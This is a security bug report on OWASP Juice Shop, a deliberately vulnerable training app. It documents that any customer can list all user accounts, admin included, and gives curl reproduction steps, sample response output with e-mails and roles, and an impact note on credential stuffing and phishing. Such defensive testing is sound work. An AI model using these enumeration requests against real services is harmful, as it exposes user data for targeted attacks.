# JS-003 Any customer can list every user account, admin included

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S2 Major                                                                                                                   |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-28, US-29                                                                                                               |
| OWASP       | A01:2025 Broken Access Control · API5:2023 Broken Function Level Authorization                                             |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/access-control.spec.ts` (`DEFECTS.userList`)                                                 |

## Preconditions

One signed-in customer (A).

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
curl -s -w '\nHTTP %{http_code}\n' "$BASE/api/Users" -H "Authorization: Bearer $TOKEN_A" | cut -c1-400
# How many accounts, and is the admin among them?
curl -s "$BASE/api/Users" -H "Authorization: Bearer $TOKEN_A" | jget data.length
curl -s "$BASE/api/Users" -H "Authorization: Bearer $TOKEN_A" | jget data.0.email
```

## Expected

HTTP 403. Listing all accounts is an administrator function.

## Actual

HTTP 200 with every account in the shop: e-mail, role, `lastLoginIp`, `deluxeToken` field and timestamps. The first
entry is the administrator. Password hashes are not in this response.

## Evidence

```text
{"status":"success","data":[{"id":1,"username":"","email":"admin@juice-sh.op","role":"admin","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png","isActive":true,...},{"id":2,"username":"","email":"jim@juice-sh.op","role":"customer",...
HTTP 200
count 58 · admin present: true
keys: id,username,email,role,deluxeToken,lastLoginIp,profileImage,isActive,createdAt,updatedAt,deletedAt
```

`GET /rest/user/authentication-details` gives a customer the same list (passwords masked as `********`), so fixing
one endpoint alone does not close the exposure.

## Impact

A full list of e-mail addresses and roles is the starting point for credential stuffing and phishing, and it names
the privileged accounts to target first.
